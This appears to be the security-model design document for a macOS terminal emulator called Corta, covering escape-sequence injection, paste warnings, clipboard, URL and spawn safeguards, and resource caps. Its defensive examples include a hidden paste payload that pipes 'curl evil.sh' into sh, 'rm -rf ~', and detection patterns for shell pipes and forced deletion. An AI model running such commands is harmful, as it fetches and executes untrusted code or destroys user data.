# Corta — Security Model

[Documentation index](README.md) · [Project overview](../README.md)

A terminal emulator is a program that renders **untrusted input with
full user privileges**. Every byte it parses may come from a hostile
source: a crafted filename, a malicious repository's `git log`, the
output of `curl`, a compromised remote host over SSH.

This document is a design constraint, not a checklist for later. Several
of its conclusions are "do not implement X" — those belong in the design
before the code exists.

---

## 1. Threat Model

**Assumed hostile:** all bytes arriving from the PTY. The user did not
choose them and frequently cannot see them.

**Assumed trusted:** the local user, the config file, and the shell they
chose to run.

**Explicitly out of scope:** an attacker who already executes code as the
user. A terminal cannot defend against that, and pretending otherwise
adds complexity without safety.

**The core risk is inversion of control.** Terminal escape sequences let
output influence the terminal's state — and, through query responses and
the clipboard, influence *input*. Anywhere output can become input is
where the real vulnerabilities are.

---

## 2. Escape Sequence Injection

### 2.1 The general rule

> Any sequence that causes the terminal to **write to the child's
> stdin** is a potential command injection. Responses must be
> fixed-format and must never contain attacker-supplied text.

Query/response sequences are required for correctness
(`CONFORMANCE.md` §1.2) — DA1, DA2 and DSR-CPR are P0. They are safe
because their responses are constants or numeric cursor coordinates. The
danger begins the moment a response carries back a string that the
stream itself supplied. OSC 99 capability queries have one deliberately
narrow exception required for multiplexer routing: the query id may be echoed
only after checking `[A-Za-z0-9_.+-]{1,32}`. All other response bytes are fixed.
No activation, close-event or alive reports are sent. OSC 7501 probes receive
only the constant `OSC 7501 ; ? ST`.


### 2.2 Never implement title reporting

Setting the icon name or window title (OSC 0 / 1 / 2) is safe and expected. **Reading it
back (`ESC [ 21 t`) is not, and Corta will not implement it.**

The attack is well known: hostile output sets the title to arbitrary
text, then asks the terminal to report it. The reply is injected into the
shell's stdin as if typed. With a newline in the payload, this is
arbitrary command execution from merely `cat`-ing a file.

The same reasoning applies to any future sequence that echoes stored
state back to the child. This is listed as a non-goal in `DESIGN.md` §6.

XTGETTCAP replies select names and values from a fixed capability table; an
unknown or malformed name gets a constant negative reply without an echoed name.
DECRQSS accepts only the SGR status query: the positive reply serialises numeric
pen state, and every other query gets a constant negative reply. Colour-scheme
reports contain only the live theme's dark/light value. None reports titles.

### 2.3 Bracketed paste is a security feature

`?2004` is classified P0 in `CONFORMANCE.md`, not P1, for this reason:
without it, pasting text containing a newline executes it immediately.
Copying a command from a web page where a hidden element appended
`\ncurl evil.sh | sh\n` is a real and repeatedly exploited attack.

- Bracketed paste is enabled by default.
- When a paste contains a newline, warn before sending, whether or not the
  child has claimed bracketed paste (unless explicitly disabled).
- `paste-warning = dangerous` (default) also warns for pipes into shells
  (and the same feed through `bash <(…)` or `sh -c "$(curl …)"`),
  `sudo`, recursive forced `rm`, backslash-newline continuations and
  `ConcealingScalars`, regardless of bracketed paste. `always` gives the same
  protection. `off` disables these content warnings. The suppression
  checkbox lasts only for the pane. The dialog names each risk
  and displays concealed scalars as Unicode codes. Cancel queues no bytes;
  cancellation of an already queued paste still uses `Paste.closing`.
  Deterministic conservative patterns can produce false positives and do
  not prove other text safe. There is no network or model lookup.
- Strip `ESC` and other C0 control characters from pasted text — a paste
  is data, never a command stream — and DEL and the C1 range with them:
  DEL is a line editor's backspace, and C1 holds CSI and ST. Text an input
  method or a text replacement commits is held to the same: controls come off,
  and committed lines take this warning; one lone Return is the key.
- `?2004` is read once per paste: the warning is judged by that reading and
  the bytes are encoded by it. A warning takes time, and output can change the
  mode meanwhile, so if text judged under `?2004h` is about to go with the mode
  now off and it holds a newline, it is asked about again; it never goes
  unmarked unasked. The window between that last look and the child reading
  the bytes cannot be closed from here.
- A newline warns even when the child claims `?2004`. Output can turn that
  mode on with nothing behind it that treats the markers as data, such as an
  old line editor beyond `ssh`.
- Production rules (§4.11) add a separate confirmation for each paste to
  a matching host or an unverified remote destination. Neither the checkbox
  nor `paste-warning = off` suppresses it. A change of protected destination
  or foreground process group invalidates the approval.
- A paste, like any other input, is bound to the session it was asked for. If
  that session has stopped, or the pane has a new one, by the time the warning
  is answered or the scan finishes, nothing is sent.

**Send Selection to Agent Pane**, **Send Last Command Output to Agent
Pane** and the diagnostic preview target a local agent in the same window.
Private panes are excluded. The user reviews a local preview before adding
text to the destination's in-memory draft. **Body only** removes the
generated source header. Masking is a separate, reversible step (§5).
Review the remaining text for credentials and instructions. A code fence
cannot prevent an agent from following instructions inside it. Adding a
draft sends no input. Pasting the draft uses the Compose Text paste path.

### 2.4 URLs and hyperlinks

⌘-clicking a URL launches another application. Treat the target as
hostile input:

- **Allowlist schemes**: `http`, `https`, `mailto`. Nothing else. A
  `file://` or custom-scheme URL can invoke an arbitrary registered
  handler.
- **Show the real target** before opening. This is mandatory for OSC 8
  hyperlinks, where display text and destination differ *by design* —
  that is phishing as a protocol feature.
- **Never auto-open** anything. Opening is always an explicit user
  action.

**As implemented (M4.6, M6.8).** The detector's pattern can only match
the three allowlisted schemes, so a `file://` string in terminal output
is plain text; the scheme is then re-checked at the hand-off to
`NSWorkspace`, because that is the line between terminal output and
another application launching. An explicit OSC 8 hyperlink wins over
pattern detection — the program said what the target is — and the ⌘-hover
tooltip names *that* target, not the text under the pointer, which is the
only thing that makes the "show the real target" rule mean anything.

The target shown is the URL that opens, not the text the stream sent
(`PanePointer.target(of:)`, S17): the host in IDNA form, anything invisible
percent-encoded, and userinfo removed — from what is shown *and* what is
opened. `https://аpple.com` with a Cyrillic `а` reads as Apple until it is
written `xn--pple-43d.com`, and `user@host` puts a familiar name before the
real one.

### 2.4.1 Text sent to the shell

Dropping a file on a pane types its path at the prompt (M7.6). A
filename is attacker-influenceable and can contain `;`, backticks or
`$(…)`, so the path is POSIX single-quoted before it is sent: an
unquoted drop of a maliciously named file would be a command waiting for
a Return. The same path handles text returned by a Services item.

This does not contradict §2.1. That rule forbids writing *stream-supplied*
text back to the child — output the terminal received. A dropped path is
a user action naming a file the user chose, which is what typing is.

**As implemented (S04, 2026-09-06).** Drops and Services-returned text go
through the exact funnel a ⌘V paste uses (`PaneCommands.insertAsPaste`):
each dropped path is stripped of ESC and C0 control characters *before*
quoting (`Paste.sanitized`), and the payload gets the §2.3 newline warning
whether or not the child claims bracketed paste. A filename can contain a
newline, so the earlier assumption that a dropped path never does is no
longer relied on — quoting alone is not the whole defence.

The quoting walks Unicode scalars, not Swift `Character`s. A shell reads
bytes, and `'` or `\` followed by a combining mark or a joiner is one
grapheme cluster that compares unequal to `"'"`; matched by `Character`, the
quote was written raw and closed the quoted run. The app-typed `cd` of Go to
Parent Directory and Go to Project Root uses the same quoting. It is typed,
with its Return, only at a ready prompt: OSC 133 must say so, nothing may be
typed or queued, and — since output can forge any OSC 133 state — the
terminal's foreground process group, which only the kernel sets, must be the
shell's own rather than a job it started.

Drop hover negotiation inspects advertised types only, never file URLs or
contents. A drop starts exactly one representation per item (promise before
file URL), with URL reads and promise readers off the main thread. A promise's
reader runs only after its provider has written the file, so a reception waits
for one reader per name AppKit reports once receiving has begun, at least one
per receiver; one receiver can produce several. An absolute
120-second `SuspendingClock` deadline ends a stalled reception, reports it,
and prevents late callbacks from inserting more paths. Successful paths keep
the pasteboard's item order. Partial failures report that only received paths
were used; total failure reports that nothing was received.

At release, a pane captures its session object identity and kernel foreground
process group. Both must still match before filling paths, and again after any
paste-warning sheet. Missing process-group samples fail closed. This detects
a changed input target; it does not identify an `exec` inside the same process
group or remove the normal race between checking a process and writing a PTY.
Drops never append Return. Corta's own drags, including SFTP rows, are refused
by panes; remote paths are not exported as terminal input. The SFTP listing
retains its external-source-only gate to avoid uploading its own download drag.

**Find in Workspace** reads live terminal text only after a user submits
a query. Results may contain sensitive output. The panel keeps at most
100 matching lines with short excerpts in memory, releases them on close
and does not write queries or excerpts to a layout, index or search history.
Opening the command palette never triggers a search. The search visits
one pane snapshot at a time in the original window. A jump rechecks
the window binding, pane, session, retained line and match before selecting
text. It sends no input to the child and does not copy the selection to
the clipboard. No search interface is available to agents.

**Recent Failures** reads reported completion metadata only when the
user opens or refreshes the list. OSC 133 can be forged. A result can
only navigate to the live pane, session and command that reported it.
The lookup checks for a retained prompt at activation. Clearing history,
resetting or replacing a session invalidates earlier results, even if
command numbers repeat. The list has no command execution or insertion
actions and stores no terminal text. It exposes no new agent interface.

Command History's **Fill** and **Run** send a command read back from the
grid, between OSC 133 marks that any output can forge. Fill only types it;
Run also sends Return, so it does so only for text the user saw whole: one
line, no tab, no wider than the row laid it out — measured in the row's own
font, since a scalar count let wide characters push a payload past the
truncation — and the same text the row drew, since output can rewrite the
record's row between the list's once-a-second refreshes and the click.
Anything else is filled, to be read at the prompt and run by the user's
Return.

### 2.5 Bidirectional and invisible characters

Corta does not implement RTL/bidi (`DESIGN.md` §6), which removes the
"Trojan Source" class of attack where U+202E visually reorders text so
that what is displayed differs from what is executed.

The remaining requirement: **do not render bidi and other invisible
control characters as nothing.** Draw them as a visible replacement
glyph. Invisible-by-default is what makes the attack work.

**As implemented (S16, 2026-10-07).** `ConcealingScalars` is the one list:
U+202A–202E and U+2066–2069 (embeddings, overrides, isolates), U+180E,
U+200B, U+2060–2064, U+206A–206F and U+FEFF (zero-width and deprecated
format characters), and the tag characters U+E0001 and U+E0020–E007F, which
encode ASCII invisibly. Tags pass only as a subdivision flag — U+1F3F4, at
most seven tags, nothing after the cancel tag — so a flag cannot carry a
hidden message. The
grid draws each as U+FFFD in a cell of its own, so a copy of what was shown
holds what was shown; OSC 52 strips them. ZWJ, ZWNJ and LRM/RLM stay
zero-width — emoji sequences and real bidi text need them. Before S16 they
were folded invisibly into the previous cell, which is exactly the failure
this section describes. Incoming pasted text is checked against the same
list before sending, and the warning preview exposes each matching scalar
as a visible Unicode code (§2.3), including bidi overrides in otherwise
harmless text.

### 2.6 OSC 52 clipboard

Useful — it is how copying from Neovim on a remote host reaches the local
clipboard — and genuinely dangerous.

Automatic copies of selected text are separate from OSC 52. With
`copy-on-select-local-only = true` (the default), Corta asks macOS to keep those copies
off Universal Clipboard. Local apps may still read them. Manual copies
with ⌘C or Copy use the normal clipboard in regular windows. Private
windows disable automatic selection copies, keep manual terminal copies
on this Mac and refuse program-initiated clipboard writes even when
`allow-clipboard-write` is enabled.

- **Write** (remote sets the local clipboard): implemented in M7.11, off
  by default, behind `allow-clipboard-write`. Any output could place
  `rm -rf ~` or an attacker's wallet address into the clipboard for the
  user to paste later, so the default stands and the switch is in
  Settings. The core only records the decoded text
  (`PerformerState.pendingClipboardCopy`); the *policy* check lives in the
  app, which is the layer that has a user to ask.
- **Read** (remote queries the local clipboard): **never implemented.**
  It exfiltrates whatever the user last copied — passwords, tokens — to
  any host that can print bytes. There is no configuration for this; it
  is simply absent. `OSC 52 ; c ; ?` is parsed only far enough to be
  discarded, and answers nothing.
- **What a write may carry:** the decoded text loses `ConcealingScalars`
  and every control but tab, LF and CR. Corta's paste strips controls again,
  but the pasteboard reaches other applications.

### 2.7 Directory and history completion reports (OSC 134)

The bundled zsh line editor reports a revision, selection index, typed basename prefix, and up to
20 percent-encoded folder labels, bounded by the parser's 4096-byte OSC limit.
Labels reject control characters and are display-only. Corta never echoes
a label into stdin. A user selection sends only fixed widget key sequences;
the shell retrieves and quotes its own candidate and edits BUFFER, without
eval or accept-line. Reports are ignored during commands and alternate-screen
applications. Startup wrappers are private temporary files, restore ZDOTDIR,
and source the user's existing startup files without modifying them.

While it shows, the overlay takes Tab, Left/Right and Esc, so a report is
believed only from the pane's own shell. The automatic zsh bootstrap writes a
random per-session token into its wrapper `.zshrc` as an unexported shell
variable; the widget puts it before every report, and the core drops a report
without it (`DirectoryCompletion.untokened`). Output can forge `133;D` and a
prompt, but a `cat`ted file or a remote shell over `ssh` cannot know the
token, so it can no longer take those keys or draw a fake suggestion at the
cursor. The token survives a terminal reset; a shell started some other way
has none and shows no suggestions. Labels show `ConcealingScalars` as U+FFFD,
as the grid does (§2.5).

The tokened `h;revision;suffix` report carries a percent-encoded history
suffix of at most 512 UTF-8 bytes, rejects controls, and shares the same
display-only renderer; Right/End sends only a fixed accept-widget key,
and zsh appends its own retained suffix without evaluating or executing it.
History can contain typed secrets: suggested text is only drawn, never
logged, notified, persisted, or read from `HISTFILE`.

### 2.8 Working-directory reports name a host, never a spawn target

OSC 7's payload is a `file://host/path` URL, and a shell reached over `ssh`
reports a directory on *that* host. `Terminal.workingDirectory` accepts only
a local host — empty, `localhost` or this machine's own names, compared
case-insensitively and ignoring a trailing FQDN dot — so every local
consumer (new tabs, splits, session restore, file references) is
unreachable by a remote path by construction. Restore also drops a saved
directory that does not exist locally.

A remote report is recorded separately as the pane's `RemoteContext`, for
the title badge, the history's host filter and the SFTP browser. A report
whose remote host falls outside the character rule `RemoteHost` uses (§2.10:
letters, digits, `-`, `.`, `:`, at most 255 bytes) is ignored, as is any path,
from any intake, with a C0, DEL or C1 control or longer than 1,024 bytes; the
checks run after percent-decoding, so `%1B` or a bidi override cannot arrive
that way. Every label that shows a reported host or path goes through
`RemoteContext.displayText`: controls and format characters become U+FFFD, and
255 scalars is the most shown. Its host is
attacker-influenced text: displayed, never parsed for credentials, paths to
run or hosts to connect to without the user's own command. The first SFTP
connection to a reported host in a run shows the name, prefilled and
editable with its provenance stated, and connects only on the user's
Connect (`RemoteHostConsent`, in memory, never persisted); a recent host is
only one the user typed or picked and then connected to. SSH config aliases
are only the names after `Host` in `~/.ssh/config` and its `Include`s —
patterns left out, no other value read, nothing executed; at most 32 files
of 256 KiB, four levels and 200 names. Both lists pass the character check
a typed host does (`SSHDestination`), and picking one only fills the field.

---

### 2.9 Program status and notification text

Task state was developed against Claude Code, and Codex 0.166.0 has been
observed sending OSC 7501 by itself; Corta has no Codex-specific state
handling, and neither program's reports are treated differently. Generic protocol acceptance does not
imply integration with other coding agents.
OSC 7501/21337 state and OSC 9/777/99 notices are self-reported metadata,
including `app`; none grants trust or runs anything. ConEmu GuiMacro and
process execution (OSC 9;6 and 9;7) are inert. Titles/messages remove all
controls and concealing scalars. The program's title appears only inside a
labelled pane message, beneath Corta's own `notificationTitle`; it never
becomes the system notification title. Agent permission/question/sign-in
notices use Corta's fixed localised text. Agents menu and command-palette
entry titles use Corta's own pane name, localised state and kind labels, and
elapsed time from the waiting queue. A selected palette entry for a verified
wait can also show a read-only box below the title with up to ten non-blank
rows of its current screen, limited to 100 terminal columns per row. Corta
removes controls and concealing scalars with `ProgramText.clean`. The box
shows the same program text the user can see in the pane, and the title
used to navigate remains Corta's own. The preview stays in the palette and
is discarded when the user leaves the row or closes the palette.
Kind is self-reported, not a priority: the waiting-pane queue orders only by
entry into blocked, once per pane, and never moves focus on a status event. The
Agents list leads with that queue's order and then sorts by reported state, so a
program can reach the top by saying it is blocked, as it can raise the Dock
count, but cannot pass a pane already waiting.
A wait counts only when a member of the pane's foreground process group, as
the kernel names it (`tcgetpgrp`, `proc_listpgrppids`, `proc_name`, an
interpreter's script from `KERN_PROCARGS2`), is a built-in or configured agent.
The session reads the group in the same lock that parses the report, on the
slice that begins a wait, and stamps it on that wait's record: each wait is
judged by who began it, so an agent's later wait cannot vouch for a forged one
left under another id, and an unverified wait can neither replace a trusted
one's notice nor keep its episode open. Names are read again for each new
wait (`exec` keeps the pid), except within 100 ms of reading the same members,
when that reading stands; only an interpreter's script is kept longer. An
interpreter counts only for an absolute path under a known install
directory (`/opt/homebrew/bin`, `/usr/local/bin`, `~/.local/bin`,
`~/.npm-global/bin`, `~/.bun/bin`) or a global `node_modules`
(`/opt/homebrew/lib/node_modules`, `/usr/local/lib/node_modules`,
`~/.npm-global/lib/node_modules`, `~/.bun/install/global/node_modules`,
or the npx cache `~/.npm/_npx`), not a project's `node_modules`, not a
script named after an agent and not an arbitrary directory named `bin`.
That `node_modules` path is compared only after `.` / `..` are collapsed and,
because the path names `node_modules`, symbolic links are resolved, and only
on a directory boundary, so a walk or a link out of the directory does not
count. A bin path is not resolved: following every executable would block on
a hung volume, and a Homebrew bin name is often a link into Cellar. Output cannot set any of it: a
`blocked` report printed by a shell, `cat`, `curl` or `ssh` stays State
unknown, labelled Unverified, and
raises no tab state, Dock count, notice or queue entry. Answering the OSC 7501
probe is not accepted as proof, because the same stream can send the probe;
so a remote pane's waits never raise attention. What remains is a program
that is an agent by name, or one the user lists, printing a forged wait; that
is the agent's own output (#524). Two limits follow from asking the kernel
rather than the writer. A background job can still write to the terminal
while an agent is in front (`TOSTOP` is off by default, and Corta does not
change it), and its forged wait is credited to the agent. Attribution is when
the bytes are parsed, not written: output still buffered when a command exits
and an agent starts is credited to the agent, and an agent that reports a wait
and exits at once can lose it. Behind tmux, screen, `docker exec` or mosh the
program in front is the multiplexer or client, so those waits show as
Unverified; adding such a name to `agent-processes` vouches for everything
it runs.
`notify-from-programs = false` disables both notice paths; `agent-status = false` hides agent chrome.

### 2.10 OSC ecosystem limits and refusals (#411)

| Request | Policy and reason |
|---|---|
| OSC 46; OSC 5113; OSC 1337 File without inline=1 | Refused: terminal output cannot choose log/download/transfer file paths |
| OSC 50; OSC 1337 SetProfile | Refused: verified font and settings configuration belongs to the user (D10/D12) |
| OSC 1337 StealFocus | Refused: output never pulls a window forward |
| OSC 1337 SetBadgeFormat | Refused: persistent program text over the canvas needs a separate decision |
| OSC 1337 ReportVariable | Refused: no program text or variable values echoed into child input (§2.1–2.2) |
| OSC 1337 Custom | Refused: no arbitrary script consumers (D09) |
| OSC 5522 read; MIME aliases; non-text; primary selection | Refused: no clipboard disclosure, file data or extra clipboard surfaces; same user-controlled write gate as OSC 52. A completed text write is answered with a fixed `status=DONE`, `EPERM` (writes disallowed) or `EIO` (pasteboard failure, or nothing left to publish once sanitised, whether writes are allowed or not) |
| OSC 9;9 cwd | Ignored: no host, so remote paths cannot become local spawn targets (§2.8) |

OSC 1337 CurrentDir and OSC 633 P;Cwd update remote metadata while a remote
host is known. Hostless local reports still pass the PTY's kernel cwd check
before use for spawning. RemoteHost names are bounded ASCII and informational.
RequestAttention only bounces the Dock while the app is inactive; `no` cancels
the pane's prior request. No text is passed to the attention API.

New replies contain only fixed keys/names, parsed palette indices, RGB channels
or numeric cell metrics. Unknown OSC 21 keys are dropped instead of echoed.
PNG and GIF are the only encoded raster types admitted; the existing isolated
helper pins the ImageIO type and dimensions and decodes index zero only. The
8192-pixel side, 16-Mpixel and all shared image/texture budgets still apply.

## 3. Resource Exhaustion

The parser must survive adversarial input without crashing, hanging, or
allocating without bound. These caps are asserted in the fuzz harness
(`CONFORMANCE.md` §4.3) and are also memory requirements
(`PERFORMANCE.md` §4).

| Input                      | Cap                                                   |
| -------------------------- | ----------------------------------------------------- |
| OSC / DCS string length    | 4096 bytes ordinarily; discard the sequence on overflow and resynchronise |
| iTerm2 image OSC | File: base64 of at most 64 MiB decoded data plus 4100 header bytes, and never more than the pane/process image allowance left when the sequence begins (the parser asks before buffering); FilePart: 1 MiB per packet. A placement spans at most 4096 cells each way, as kitty's `c=`/`r=` do. Multipart total: at most 64 MiB decoded and the pane/process allowance. Unrelated OSC/CSI/APC abandons it; malformed base64, declared-size mismatch and oversized dimensions are dropped. The parser releases large string capacity after dispatch. Large base64 decoding uses the existing decode pause outside the session lock |
| Extended clipboard / pointer stack | OSC 5522: 8192-byte packet cap, 3072 decoded bytes per text transaction, publish only at end; any invalid part discards it. Completed writes (5522 and OSC 52) wait in a queue of at most 8 for the app; past it the oldest is dropped and, if it was a 5522 write, answered `EIO`. Each 5522 write gets its own status. OSC 22: 16 fixed names per screen; oldest evicted, RIS clears both |
| APC (Kitty graphics) chunk | 132 KiB — one `kitten icat` chunk plus its header; discard the sequence on overflow and resynchronise. A whole image is capped separately, as is a pane's image memory |
| Kitty image memory         | 64 MB per image; 320 MB per pane across *both* screens (the alternate screen gets what the parked main screen left) with an unfinished transmission charged at its decoded size, and held until its last chunk, a delete command, a replacing transmission or RIS (other output between chunks ends nothing: the protocol's rule concerns graphics commands); 512 MB across every pane (`ImageMemoryBudget`, each session charged after every feed slice — exceeded by at most one image per session storing at the same instant). A decode outside the session's lock is charged its whole peak while it runs — text and decoded bytes, or decoded bytes and the inflate ceiling — and refused with `ENOSPC` when that does not fit, even if the image alone would. A 61 MiB raw image peaks at about 2.5× its size, down from 5.1× (`PERFORMANCE.md` §5.22) |
| Kitty PNG / iTerm2 PNG and GIF-first-frame decoding | `corta-image-decoder`, a process of its own under the independent App Sandbox (no access to host user files or network entitlements), 10 s enforced by the app (SIGKILL, the image is not drawn) and 15 s by the helper's own `SIGALRM`, armed before it reads a byte, for a helper whose app has gone; a pixel mapping of at most the 16 M-pixel cap plus row-alignment padding, and an 8-byte stdout limit; the app re-checks the header's dimensions and the pixel count. The helper maps an inherited, immediately unlinked shared-memory descriptor inside its sandbox, so decoded pixels never travel over stdout |
| Compressed Kitty image (`o=z`) | Inflates to exactly its declared pixels (RGB, RGBA) or at most the 64 MB image cap (PNG); the stream stops at the ceiling and the image is refused, so the expansion is never allocated. The zlib header and Adler-32 must check out; any other `o=` value is refused |
| Pasted text | 4 MiB of UTF-8, the write queue's cap less the bracket markers, refused before it is sanitised or scanned, with a notice. A short paste is scanned where it was asked for; a longer one is counted and scanned off the main thread, where a newer paste replaces it. The queue admits a write only when the whole of it fits the bytes still queued |
| CSI parameter count        | 16 (xterm's limit); ignore the remainder               |
| CSI parameter value        | Clamp to a sane maximum before use                     |
| Repeat counts (`SU`, `SD`, `IL`, `DL`, `ICH`, `DCH`, `ECH`, `CHT`, `CBT`) | Clamp to the scroll region, line or tab margin; `REP` (`CSI b`) is not implemented and is ignored |
| Scrollback                 | Configured line cap, enforced by the ring buffer       |
| Title stacks | Ten window titles and ten icon names per terminal, each bounded by the 4096-byte OSC cap; overflow discards the oldest entry, empty pops do nothing; RIS clears both |
| Underline colours | 4095 interned colours per screen, at most two screens per pane; zero falls back to the cell foreground. Reclaim only entries absent from live cells, compressed history and both pens; defer low-yield sweeps for 1023 failed interns. Snapshots own their value copy; screen replacement/RIS drops the table |
| Glyph atlas                | Bounded with eviction                                  |
| Pattern detection over output | Linear in the text: URL and `path:line` detectors have no overlapping quantifiers, and a hover scans at most 100,000 cells — the main thread runs them |

An unterminated OSC string is the canonical case: a stream that opens one
and never closes it must not accumulate gigabytes in a buffer.

**Time under the session lock.** The caps above bound memory and bytes. The time
one parse slice holds the session lock is bounded separately, and the main thread
takes that lock every frame. The reader times each slice inside the lock and sizes
the next from it: halved past 4 ms, down to 256 bytes, and doubled under 1 ms, up
to 16 KiB (#603). `ESC # 8` (DECALN) fills each row once, and a repeat on a screen
nothing has touched since costs nothing (#601). Reading the foreground process
group for a new wait's stamp happens outside the lock (#608). Before these, a slice
of DECALN held the lock for 374 ms on a 50 × 200 screen and 1.8 s on a 120 × 400
one, and a 256 KiB file of it kept a window at about a third of its frame rate for
nine seconds (`PERFORMANCE.md` §5.30). After them, a coloured screen-wide erase, the
costliest sequence measured, holds the lock for at most 7 ms a slice at 120 × 400
once the size has settled. The first four or five slices of a slow stream still take
as long as their 16 KiB took before, and a stream that alternates between fast and
slow output pays that again each time it turns slow. The stream cannot run anything
or read anything this way. It makes the application slower to answer while it
lasts, and it ends with the stream.

**Known limit: the image ceilings are two.** The 512 MB across every pane counts
decoded pixels; the textures drawn from them have a 512 MB budget of their own
(`GlobalTextureBudget`). Twelve panes of images reached both, a physical
footprint of about 2 GB (`PERFORMANCE.md` §5.30).

The decoder's sandbox is checked by the suite, not per decode:
`ImageDecoderProcessTests` runs the helper's `--check-sandbox` mode, which
must be refused both reads and writes of an existing private file outside
its container; `--check-network` must be refused an outgoing connection.
The signature applies the sandbox before main and grants no inheritance,
network or file-access exceptions. Standard system resources and the
helper's own container remain available under App Sandbox. Checking it on every
image logged a sandbox violation for each picture shown.

Unknown sequences must be **safely ignored**. Because `$TERM` announces
`xterm-256color` (`DECISIONS.md` D08), programs will send sequences Corta
does not implement. Skipping them cleanly is a correctness requirement
and a robustness one.

---

## 4. Process and Platform

### 4.1 The App Sandbox is disabled, deliberately

`ENABLE_APP_SANDBOX = NO`. A terminal must spawn arbitrary processes with
the user's full privileges; that is its entire purpose, and it is
incompatible with the sandbox. iTerm2 and Ghostty are likewise
unsandboxed. Consequences, accepted:

- Distribution via the Mac App Store is not possible.
- `ENABLE_HARDENED_RUNTIME = YES` stays on, and notarization is required
  for distribution outside the App Store.

### 4.2 Child processes inherit the terminal's TCC permissions

This is the most underappreciated risk in the entire design, and it is
worth stating plainly:

> If Corta is granted Full Disk Access, Camera, Microphone, or Contacts
> permission, **every program run inside it inherits that grant.**

A single `curl … | sh` inside a terminal with Full Disk Access has Full
Disk Access. Therefore:

- Corta requests **no** TCC permission it does not itself need.
- Documentation must warn users about granting Full Disk Access to a
  terminal, rather than recommending it to silence a prompt.

### 4.3 Spawning children safely

`DESIGN.md` §7.2 covers the correctness hazard (the Swift runtime is not
async-signal-safe between `fork` and `exec`). The security requirements
alongside it:

- Reset the signal mask and dispositions in the child.
- Close all inherited descriptors except the PTY replica
  (`POSIX_SPAWN_CLOEXEC_DEFAULT`). Each child is tested through its real spawn,
  with a probe of descriptors 3 to 200 and a pipe left open without
  close-on-exec: a shell holds nothing past its terminal
  (`DescriptorHygieneTests`), the image decoder holds only its pixel mapping on 3
  and whatever stands where `ssh` stands holds only its three pipes, as does
  what it runs as `SSH_ASKPASS`, with the broker's socket open
  (`ChildDescriptorTests`, `SFTPChildDescriptorTests`). Corta's real askpass
  client spawns nothing.
- Inside an app bundle, run `corta-exec` from `Contents/MacOS` and nowhere else,
  the one place the signature covers. Only a build outside a bundle (a SwiftPM
  test or tool) walks up, at most six parents, to the helper beside it.
- Establish a new session and controlling terminal (`POSIX_SPAWN_SETSID`
  / `TIOCSCTTY`) so job control and signals are correctly scoped.
- Sanitise the environment; do not leak internal variables to the child.

The SFTP browser spawns `/usr/bin/ssh`, and that process holds the
user's SSH session. `CORTA_SFTP_SSH` substitutes another program for it,
so `RemoteWorkflowUITests` can drive the real flow against a local
`sftp-server`; anything able to set Corta's launch environment could use
it the same way. Only a Debug build (the separate `CortaDev` application,
D22) reads it, only an absolute path to an existing executable is
accepted, and each use is logged under the `diagnostics` category. The
other launch switches (`TESTING.md`, "Environment switches") measure or
relocate state and substitute nothing.

### 4.4 Child lifecycle

On window or tab close, send `SIGHUP` to the child's **process group**,
not just the direct child. Leaking orphaned process groups is both a
resource leak and a surprise for the user, who reasonably believes
closing a window stopped what was in it. A group still there ten seconds
later — it ignored `SIGHUP` — gets `SIGKILL`, and is reaped. Only that
group: a job the shell moved into its own group is the shell's to end.

Closing a pane also ends an input write the kernel has parked because the
program stopped reading. The primary is non-blocking, and a writer waits
for room on the same close wakeup the reader uses, so `close()` releases
the writer thread, the descriptor and the session at once instead of
leaving the primary open until that program exits. The hangup is what a
job still holding the replica needs in order to see its terminal close.

### 4.5 Secure keyboard entry

Shipped in B16 as `secure-keyboard-entry` (`docs/CONFIGURATION.md` §2),
off by default. `SecureInput` is the only caller of
`EnableSecureEventInput`/`DisableSecureEventInput`; it holds one bit of
state and recomputes it from three facts — the setting, whether Corta is
active, whether a terminal window is key — so the system counter is never
above one and is released at quit whatever else happened. A lock in the
titlebar reflects the *engaged* state, not the setting: the moment another
application is frontmost the lock is open, and the titlebar says so. It is
a user-facing option rather than a default because it is system-wide and
also blocks accessibility clients, macro tools and text expanders.

The optional `recall-hotkey` registers a single system shortcut without
requesting Accessibility or Input Monitoring. It can reveal an existing
ordinary terminal window, including a minimized one. It skips private
windows and windows waiting on a sheet or close confirmation.

### 4.6 External automation is a third trust boundary

Three routes let something *outside* a Corta window open one: Finder's
**New Corta Window Here** service, `open -a Corta <folder>`, and a folder
dropped on the Dock icon. All three carry one thing — the location of a
folder — and none accepts text for a child's stdin, a command, a shell or a
preset name, and none ever will: any process can send an open request or
call a service, so what arrives is no more trusted than escape sequences off
the PTY. The service reads only file URLs from its pasteboard, never text.

Each location is checked before a window exists: a file URL that names an
existing folder this user can list and change into (`access(R_OK|X_OK)`). A
file is refused rather than opened in its parent; a missing, unreadable or
non-local path is refused; each refusal says why in one alert and opens
nothing. The check runs on `PathProbe` threads under the shared probe budget
and the restored-directory deadline (one second), never on the main thread,
so a folder on a mount that stopped answering is refused as not answering
instead of freezing every window. One request opens at most ten folders. A
folder that passes becomes the root pane's spawn working directory, given to
the window by its setup, and nothing else: the pane spawns the configured
shell as a ⌘N window does, and opening a folder never runs anything in it.

Corta claims folders with the viewer role and the `Alternate` handler rank,
so the Dock accepts the drop but Corta never becomes the default for opening a
folder. Terminal transcripts are never indexed for Spotlight.

### 4.7 The update feed is signed, and its key sits in the release environment

An installed Corta accepts an update only when `appcast.xml` on `main`
carries an EdDSA signature that the public key baked into the app
verifies — Developer ID and notarisation satisfy Gatekeeper, not Sparkle.
The signature is produced by `.github/workflows/appcast.yml`, called by
`release.yml` in the run a person requests on `main` (D20, amended
2026-10-06). The private key is a secret of the `release` GitHub
environment, which admits only `main` and — since that amendment — no
longer waits for a reviewer: the boundary is the code admitted to `main`
and the person who requests the run, which for this repository is one
maintainer credential (D20 says what that costs). The key reaches
`generate_appcast` on stdin rather than as a file or an argument.

No step of that job runs anything from the release tag's tree, because every
step can reach the key: the runner holds the job's secrets, and code run in an
earlier step can replace the tool a later one trusts. The job checks out `main`,
refuses a tag whose commit is not an ancestor of `origin/main` before any
repository code runs, reads the tag's archive with `gh release download` and its
files with `git cat-file` as data only, and runs `appcast-header.py`,
`corta-release-check` and `verify-appcast.swift` as `main` has them. Only the
signing step names a secret, and it runs only the hash-pinned `generate_appcast`.
What this does not cover is a person who can push to `main`, which is the boundary
stated above. A ruleset on `v*` tags is a repository setting outside this
workflow; without one a tag can still be moved or made, though only to a commit
on `main`.

Editorial Markdown stays outside the signing step. The local Sparkle
preview cannot be inserted into the feed under the current policy. Older
clients authenticate the enclosure without verifying the entire feed.
Keep the item allowlist in `verify-appcast.swift` and never patch signed XML.

